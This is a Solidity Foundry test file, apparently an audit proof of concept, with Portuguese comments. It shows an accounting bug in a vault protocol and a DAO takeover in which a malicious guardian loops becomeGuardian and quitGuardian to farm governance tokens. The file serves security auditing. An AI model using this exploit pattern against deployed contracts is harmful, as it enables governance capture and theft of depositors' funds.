// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import {Test, console} from "forge-std/Test.sol";
import {VaultSharesTest} from "../../test/unit/concrete/VaultSharesTest.t.sol";
import {VaultGuardiansBaseTest} from "./unit/concrete/VaultGuardiansBaseTest.t.sol";
import {VaultShares, IERC20} from "../src/protocol/VaultShares.sol";
import {VaultGuardianGovernor} from "../src/dao/VaultGuardianGovernor.sol";
import {VaultGuardianToken} from "../src/dao/VaultGuardianToken.sol";

contract ProofOfCodes is VaultSharesTest {
    function testWrongBalance() public {
        // Cunhar 100 ETH
        weth.mint(mintAmount, guardian);
        vm.startPrank(guardian);
        weth.approve(address(vaultGuardians), mintAmount);
        address wethVault = vaultGuardians.becomeGuardian(allocationData);
        wethVaultShares = VaultShares(wethVault);
        vm.stopPrank();

        // imprime 3.75 ETH
        console.log(wethVaultShares.totalAssets());

        // Cunhar mais 100 ETH
        weth.mint(mintAmount, user);
        vm.startPrank(user);
        weth.approve(address(wethVaultShares), mintAmount);
        wethVaultShares.deposit(mintAmount, user);
        vm.stopPrank();

        // imprime 41.25 ETH
        console.log(wethVaultShares.totalAssets());
    }
}

contract DaoTakeOver is VaultGuardiansBaseTest {
    bytes[] functionCalls;
    address[] addressesToCall;
    uint256[] values;

    function testDaoTakeover() public hasGuardian hasTokenGuardian {
        address maliciousGuardian = makeAddr("maliciousGuardian");
        uint256 startingVoterUsdcBalance = usdc.balanceOf(maliciousGuardian);
        uint256 startingVoterWethBalance = weth.balanceOf(maliciousGuardian);
        assertEq(startingVoterUsdcBalance, 0);
        assertEq(startingVoterWethBalance, 0);

        // 0. Flash loan dos tokens, ou simplesmente compre uma quantidade por 1 bloco
        VaultGuardianGovernor governor = VaultGuardianGovernor(payable(vaultGuardians.owner()));
        VaultGuardianToken vgToken = VaultGuardianToken(address(governor.token()));

        // Guardian malicioso acumula tokens
        weth.mint(mintAmount, maliciousGuardian); // A mesma quantidade que os outros guardians
        uint256 startingMaliciousVGTokenBalance = vgToken.balanceOf(maliciousGuardian);
        uint256 startingRegularVGTokenBalance = vgToken.balanceOf(guardian);
        console.log("Saldo de VGToken Malicioso:", startingMaliciousVGTokenBalance);
        console.log("Saldo de VGToken Regular:", startingRegularVGTokenBalance);

        vm.startPrank(maliciousGuardian);
        for (uint256 i; i < 10; i++) {
            weth.approve(address(vaultGuardians), weth.balanceOf(maliciousGuardian));
            address maliciousWethSharesVault = vaultGuardians.becomeGuardian(allocationData);
            IERC20(maliciousWethSharesVault).approve(
                address(vaultGuardians), IERC20(maliciousWethSharesVault).balanceOf(maliciousGuardian)
            );
            vaultGuardians.quitGuardian();
        }
        vm.stopPrank();

        uint256 endingMaliciousVGTokenBalance = vgToken.balanceOf(maliciousGuardian);
        uint256 endingRegularVGTokenBalance = vgToken.balanceOf(guardian);
        console.log("Saldo de VGToken Malicioso:", endingMaliciousVGTokenBalance);
        console.log("Saldo de VGToken Regular:", endingRegularVGTokenBalance);
    }
}